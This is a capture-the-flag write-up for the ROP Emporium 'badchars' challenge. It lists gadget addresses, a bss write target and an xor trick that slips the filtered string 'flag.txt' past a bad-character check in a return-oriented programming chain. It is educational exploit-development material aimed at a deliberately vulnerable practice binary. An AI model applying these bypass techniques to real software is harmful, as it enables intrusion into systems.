## Binary Information

- `./badchars` to run the program. It told bad characters are `x`, `g`, `a`, `.` which is the component characters of `flag.txt` string.
```
└─$ ./badchars
badchars by ROP Emporium
x86_64

badchars are: 'x', 'g', 'a', '.'
> 
```

- `ghidra` to decompiled `badchars`. `main` called `pwnme`. `pwnme` and `print_file` was imported from given libc.

![main](./images/main.png)

Let's see how `pwnme` can prevent the `flag.txt` string if we send it as-is in our payload like `write4` challenge. Decompiled the given libc using `ghidra` again.
After read input into buffer, it checked whether if read data contains `x`, `g`, `a`, `.` or not. If it contains, the character in that position will be changed to `-0x15`.

![pwnme](./images/pwnme.png)

Let's try running `try.py` which try to open `flag.txt` like `write4` challenge. The result would be like this.

![fail](./images/fail.png)

- `objdump` shows us `print_file` at plt and interesting gadgets. There are one for write the data and three for modify one byte of data through `xor`, `add`, `sub`.

```
0000000000400510 <print_file@plt>:

0000000000400628 <usefulGadgets>:
  400628:       45 30 37                xor    BYTE PTR [r15],r14b
  40062b:       c3                      ret
  40062c:       45 00 37                add    BYTE PTR [r15],r14b
  40062f:       c3                      ret
  400630:       45 28 37                sub    BYTE PTR [r15],r14b
  400633:       c3                      ret
  400634:       4d 89 65 00             mov    QWORD PTR [r13+0x0],r12
  400638:       c3                      ret
```

We have to find the gadget to set the valud of `r12`, `r13`, `r14`, `r15` and `rdi` as well.
- `ROPgadget`
```
0x000000000040069c : pop r12 ; pop r13 ; pop r14 ; pop r15 ; ret
0x00000000004006a0 : pop r14 ; pop r15 ; ret

0x00000000004006a3 : pop rdi ; ret
```

Don't forget to find the address where to write which is `bss`.
- `gdb`
```
pwndbg> x/5gx 0x601038
0x601038 <completed.7698>:      0x0000000000000000      0x0000000000000000
0x601048:       0x0000000000000000      0x0000000000000000
```

Here, we've got all of important component.
- `0x400628`: modify one byte of data using xor.
- `0x400634`: write 8 bytes data to specify address.
- `0x40069c`: pop_r12_r13_r14_r14.
- `0x4006a0`: pop_r14_r15.
- `0X4006a3`: pop_rdi
- `0x400510`: print_file@plt
Note: If you have a question "Why I choose xor instead of add or sub?. Doesn't xor more difficult?". Yes that is the same question as me 😂.

## Exloit
The goal is to send the payload without bad characters(`x`, `g`, `a`, `.`). Replace those characters with the valid(in this writeup I choose `B`). Then modify those position to be the valid `flag.txt`.

First, I write `flBBBtBt` to bss, then I code the helper function to xor `B` with the correct bytes. After it was executed the string was fixed to `flag.txt`.

After ran the script, the string will change step by step.

![valid](./images/valid.png)

![a](./images/a.png)

![g](./images/g.png)

![.](./images/dot.png)

![x](./images/x.png)

Here is the final result.

![result](./images/result.png)